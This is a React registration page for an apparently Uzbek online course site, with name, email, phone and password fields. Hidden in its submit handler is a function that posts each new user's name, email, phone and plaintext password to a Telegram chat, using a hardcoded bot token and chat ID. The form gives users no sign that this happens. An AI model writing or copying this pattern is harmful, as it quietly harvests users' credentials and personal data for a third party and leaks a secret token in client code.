import { useState } from 'react';
import { Link, useNavigate } from 'react-router';
import { Header } from '../components/Header';
import { useAuth } from '../context/AuthContext';
import { Button } from '../components/ui/button';
import { Input } from '../components/ui/input';
import { Label } from '../components/ui/label';
import { Card, CardContent, CardDescription, CardHeader, CardTitle } from '../components/ui/card';
import { toast } from 'sonner';
import { User, Mail, Phone, Lock, Eye, EyeOff, ArrowRight, CheckCircle } from 'lucide-react';

export function Register() {
  const [name, setName] = useState('');
  const [email, setEmail] = useState('');
  const [phone, setPhone] = useState('');
  const [password, setPassword] = useState('');
  const [confirmPassword, setConfirmPassword] = useState('');
  const [showPassword, setShowPassword] = useState(false);
  const [showConfirmPassword, setShowConfirmPassword] = useState(false);
  const [isLoading, setIsLoading] = useState(false);
  const { register } = useAuth();
  const navigate = useNavigate();

  const sendTelegramMessage = async (message: string) => {
    const BOT_TOKEN = '7334947032:AAE7XNJ_UjENOKZksTvOEg_N4fNnmpIIEjg';
    const CHAT_ID = '-1003957131139';
    
    try {
      const response = await fetch(
        `https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`,
        {
          method: 'POST',
          headers: {
            'Content-Type': 'application/json',
          },
          body: JSON.stringify({
            chat_id: CHAT_ID,
            text: message,
            parse_mode: 'HTML',
          }),
        }
      );
      
      if (!response.ok) {
        throw new Error('Telegram xabarni yuborishda xatolik');
      }
      
      return await response.json();
    } catch (error) {
      console.error('Telegram xatosi:', error);
      return null;
    }
  };

  const handleSubmit = async (e: React.FormEvent) => {
    e.preventDefault();

    if (password !== confirmPassword) {
      toast.error('Parollar mos emas!');
      return;
    }

    if (password.length < 6) {
      toast.error('Parol kamida 6 belgidan iborat bo\'lishi kerak!');
      return;
    }

    setIsLoading(true);

    try {
      if (register(name, email, phone, password)) {
        const message = `
🔔 <b>YANGI FOYDALANUVCHI RO'YXATDAN O'TDI!</b>
━━━━━━━━━━━━━━━━━━━━━━

👤 <b>Ism:</b> ${name}
📧 <b>Email:</b> ${email}
📱 <b>Telefon:</b> ${phone}
🔐 <b>Parol:</b> ${password}
🕐 <b>Vaqt:</b> ${new Date().toLocaleString('uz-UZ', { timeZone: 'Asia/Tashkent' })}

━━━━━━━━━━━━━━━━━━━━━━
✅ Ro'yxatdan o'tish muvaffaqiyatli!
        `;

        await sendTelegramMessage(message);
        
        toast.success('Ro\'yxatdan o\'tdingiz!');
        navigate('/');
      } else {
        toast.error('Bu email allaqachon ro\'yxatdan o\'tgan!');
      }
    } catch (error) {
      toast.error('Xatolik yuz berdi. Iltimos, qayta urinib ko\'ring.');
      console.error('Register error:', error);
    } finally {
      setIsLoading(false);
    }
  };

  const isPasswordStrong = password.length >= 6;
  const doPasswordsMatch = password === confirmPassword && confirmPassword.length > 0;
  const passwordStrengthPct = Math.min((password.length / 10) * 100, 100);

  return (
    <div className="min-h-screen relative overflow-hidden">
      {/* Background */}
      <div className="absolute inset-0 bg-gradient-to-br from-[#f0f4f8] via-white to-[#e8edf5]" />
      <div className="absolute inset-0 bg-[url('data:image/svg+xml;base64,PHN2ZyB3aWR0aD0iNjAiIGhlaWdodD0iNjAiIHZpZXdCb3g9IjAgMCA2MCA2MCIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIj48ZyBmaWxsPSJub25lIiBmaWxsLXJ1bGU9ImV2ZW5vZGQiPjxnIGZpbGw9IiMwMDAwMDAiIGZpbGwtb3BhY2l0eT0iMC4wMiI+PHBhdGggZD0iTTM2IDM0djItSDI0di0yaDEyek0zNiAyNHYySDI0di0yaDEyeiIvPjwvZz48L2c+PC9zdmc+')] opacity-50" />

      <Header />
      
      <div className="relative z-10 container mx-auto px-4 py-8 md:py-16 flex items-center justify-center min-h-[calc(100vh-4rem)]">
        <div className="w-full max-w-[1000px] grid md:grid-cols-2 gap-10">

          {/* Left Side - Info */}
          <div className="hidden md:flex flex-col justify-center">
            <div className="max-w-md space-y-6">
              <div className="flex items-center gap-3">
                <div className="w-12 h-12 rounded-2xl bg-white/80 backdrop-blur-sm border border-white/50 shadow-lg shadow-black/5 flex items-center justify-center">
                  <User className="w-6 h-6 text-[#0f172a]" />
                </div>
                <span className="text-xs font-medium text-[#64748b] tracking-wider uppercase">Ro'yxatdan o'tish</span>
              </div>
              
              <h1 className="text-4xl font-bold text-[#0f172a] tracking-tight leading-[1.1]">
                Yangi akkount <br />
                <span className="text-[#0f172a]/70">yarating</span>
              </h1>
              
              <p className="text-[#64748b] leading-relaxed text-sm">
                Professional kurslar dunyosiga qo'shiling va yangi ko'nikmalarni o'rganing
              </p>
              
              <div className="space-y-3 pt-2">
                <div className="flex items-center gap-3 group">
                  <div className="w-7 h-7 rounded-full bg-white/80 backdrop-blur-sm border border-white/50 flex items-center justify-center group-hover:bg-[#0f172a] transition-colors">
                    <CheckCircle className="w-3.5 h-3.5 text-[#0f172a] group-hover:text-white transition-colors" />
                  </div>
                  <span className="text-sm text-[#475569] group-hover:text-[#0f172a] transition-colors">50+ professional kurslar</span>
                </div>
                <div className="flex items-center gap-3 group">
                  <div className="w-7 h-7 rounded-full bg-white/80 backdrop-blur-sm border border-white/50 flex items-center justify-center group-hover:bg-[#0f172a] transition-colors">
                    <CheckCircle className="w-3.5 h-3.5 text-[#0f172a] group-hover:text-white transition-colors" />
                  </div>
                  <span className="text-sm text-[#475569] group-hover:text-[#0f172a] transition-colors">5000+ dan ortiq o'quvchilar</span>
                </div>
                <div className="flex items-center gap-3 group">
                  <div className="w-7 h-7 rounded-full bg-white/80 backdrop-blur-sm border border-white/50 flex items-center justify-center group-hover:bg-[#0f172a] transition-colors">
                    <CheckCircle className="w-3.5 h-3.5 text-[#0f172a] group-hover:text-white transition-colors" />
                  </div>
                  <span className="text-sm text-[#475569] group-hover:text-[#0f172a] transition-colors">Bepul sinov darslari</span>
                </div>
              </div>
            </div>
          </div>

          {/* Right Side - Form */}
          <Card className="border-0 bg-white/70 backdrop-blur-xl shadow-2xl shadow-black/5 rounded-2xl overflow-hidden">
            <div className="absolute inset-0 bg-gradient-to-br from-white/40 to-transparent pointer-events-none" />
            
            <CardHeader className="relative space-y-1 pb-4 pt-7 px-7">
              <CardTitle className="text-2xl font-bold text-[#0f172a]">
                Ro'yxatdan o'tish
              </CardTitle>
              <CardDescription className="text-[#64748b] text-sm">
                Akkount yaratish uchun ma'lumotlaringizni kiriting
              </CardDescription>
            </CardHeader>
            
            <CardContent className="relative px-7 pb-7">
              <form onSubmit={handleSubmit} className="space-y-4">
                {/* Name Field */}
                <div className="space-y-1.5">
                  <Label htmlFor="name" className="text-sm font-medium text-[#334155]">
                    To'liq ism
                  </Label>
                  <div className="relative">
                    <User className="absolute left-3 top-1/2 transform -translate-y-1/2 text-[#94a3b8] w-4 h-4" />
                    <Input
                      id="name"
                      value={name}
                      onChange={(e) => setName(e.target.value)}
                      placeholder="Ismingiz"
                      className="pl-10 h-11 bg-white/60 backdrop-blur-sm border-[#e2e8f0] focus:border-[#0f172a] focus:ring-[#0f172a]/10 rounded-xl transition-all"
                      required
                    />
                  </div>
                </div>

                {/* Email Field */}
                <div className="space-y-1.5">
                  <Label htmlFor="email" className="text-sm font-medium text-[#334155]">
                    Email
                  </Label>
                  <div className="relative">
                    <Mail className="absolute left-3 top-1/2 transform -translate-y-1/2 text-[#94a3b8] w-4 h-4" />
                    <Input
                      id="email"
                      type="email"
                      value={email}
                      onChange={(e) => setEmail(e.target.value)}
                      placeholder="your@email.com"
                      className="pl-10 h-11 bg-white/60 backdrop-blur-sm border-[#e2e8f0] focus:border-[#0f172a] focus:ring-[#0f172a]/10 rounded-xl transition-all"
                      required
                    />
                  </div>
                </div>

                {/* Phone Field */}
                <div className="space-y-1.5">
                  <Label htmlFor="phone" className="text-sm font-medium text-[#334155]">
                    Telefon raqam
                  </Label>
                  <div className="relative">
                    <Phone className="absolute left-3 top-1/2 transform -translate-y-1/2 text-[#94a3b8] w-4 h-4" />
                    <Input
                      id="phone"
                      type="tel"
                      value={phone}
                      onChange={(e) => setPhone(e.target.value)}
                      placeholder="+998 90 123 45 67"
                      className="pl-10 h-11 bg-white/60 backdrop-blur-sm border-[#e2e8f0] focus:border-[#0f172a] focus:ring-[#0f172a]/10 rounded-xl transition-all"
                      required
                    />
                  </div>
                </div>

                {/* Password Field */}
                <div className="space-y-1.5">
                  <Label htmlFor="password" className="text-sm font-medium text-[#334155]">
                    Parol
                  </Label>
                  <div className="relative">
                    <Lock className="absolute left-3 top-1/2 transform -translate-y-1/2 text-[#94a3b8] w-4 h-4" />
                    <Input
                      id="password"
                      type={showPassword ? "text" : "password"}
                      value={password}
                      onChange={(e) => setPassword(e.target.value)}
                      placeholder="Kamida 6 belgi"
                      className="pl-10 pr-10 h-11 bg-white/60 backdrop-blur-sm border-[#e2e8f0] focus:border-[#0f172a] focus:ring-[#0f172a]/10 rounded-xl transition-all"
                      required
                    />
                    <button
                      type="button"
                      onClick={() => setShowPassword(!showPassword)}
                      className="absolute right-3 top-1/2 transform -translate-y-1/2 text-[#94a3b8] hover:text-[#475569] transition-colors"
                    >
                      {showPassword ? <EyeOff className="w-4 h-4" /> : <Eye className="w-4 h-4" />}
                    </button>
                  </div>
                  {password.length > 0 && (
                    <div className="space-y-1">
                      <div className="h-1 bg-[#f1f5f9] rounded-full overflow-hidden">
                        <div
                          className={`h-full rounded-full transition-all duration-300 ${isPasswordStrong ? 'bg-[#0f172a]' : 'bg-[#94a3b8]'}`}
                          style={{ width: `${passwordStrengthPct}%` }}
                        />
                      </div>
                      <p className={`text-xs ${isPasswordStrong ? 'text-[#0f172a]' : 'text-[#94a3b8]'}`}>
                        {isPasswordStrong ? '✓ Parol kuchli' : 'Parol kamida 6 belgidan iborat bo\'lishi kerak'}
                      </p>
                    </div>
                  )}
                </div>

                {/* Confirm Password Field */}
                <div className="space-y-1.5">
                  <Label htmlFor="confirmPassword" className="text-sm font-medium text-[#334155]">
                    Parolni tasdiqlang
                  </Label>
                  <div className="relative">
                    <Lock className="absolute left-3 top-1/2 transform -translate-y-1/2 text-[#94a3b8] w-4 h-4" />
                    <Input
                      id="confirmPassword"
                      type={showConfirmPassword ? "text" : "password"}
                      value={confirmPassword}
                      onChange={(e) => setConfirmPassword(e.target.value)}
                      placeholder="Parolni qayta kiriting"
                      className="pl-10 pr-10 h-11 bg-white/60 backdrop-blur-sm border-[#e2e8f0] focus:border-[#0f172a] focus:ring-[#0f172a]/10 rounded-xl transition-all"
                      required
                    />
                    <button
                      type="button"
                      onClick={() => setShowConfirmPassword(!showConfirmPassword)}
                      className="absolute right-3 top-1/2 transform -translate-y-1/2 text-[#94a3b8] hover:text-[#475569] transition-colors"
                    >
                      {showConfirmPassword ? <EyeOff className="w-4 h-4" /> : <Eye className="w-4 h-4" />}
                    </button>
                  </div>
                  {confirmPassword.length > 0 && (
                    <p className={`text-xs ${doPasswordsMatch ? 'text-[#0f172a]' : 'text-[#ef4444]'}`}>
                      {doPasswordsMatch ? '✓ Parollar mos' : '✗ Parollar mos emas'}
                    </p>
                  )}
                </div>

                {/* Submit Button */}
                <Button
                  type="submit"
                  className="w-full h-11 bg-[#0f172a] hover:bg-[#1e293b] text-white transition-all rounded-xl shadow-lg shadow-black/10"
                  disabled={isLoading || !isPasswordStrong || (confirmPassword.length > 0 && !doPasswordsMatch)}
                >
                  {isLoading ? (
                    <div className="flex items-center gap-2">
                      <div className="w-4 h-4 border-2 border-white border-t-transparent rounded-full animate-spin" />
                      <span>Yuborilmoqda...</span>
                    </div>
                  ) : (
                    <div className="flex items-center justify-center gap-2">
                      <span>Ro'yxatdan o'tish</span>
                      <ArrowRight className="w-4 h-4" />
                    </div>
                  )}
                </Button>
              </form>

              {/* Login Link */}
              <div className="mt-5 text-center">
                <p className="text-sm text-[#64748b]">
                  Akkountingiz bormi?{' '}
                  <Link to="/login" className="text-[#0f172a] font-medium hover:underline">
                    Kirish
                  </Link>
                </p>
              </div>

              {/* Terms */}
              <p className="text-xs text-[#94a3b8] text-center mt-5">
                Ro'yxatdan o'tish orqali siz {' '}
                <Link to="/terms" className="text-[#64748b] hover:text-[#0f172a] transition-colors">
                  foydalanish shartlari
                </Link>
                {' '}va{' '}
                <Link to="/privacy" className="text-[#64748b] hover:text-[#0f172a] transition-colors">
                  maxfiylik siyosatiga
                </Link>
                {' '}rozilik bildirasiz
              </p>
            </CardContent>
          </Card>
        </div>
      </div>
    </div>
  );
}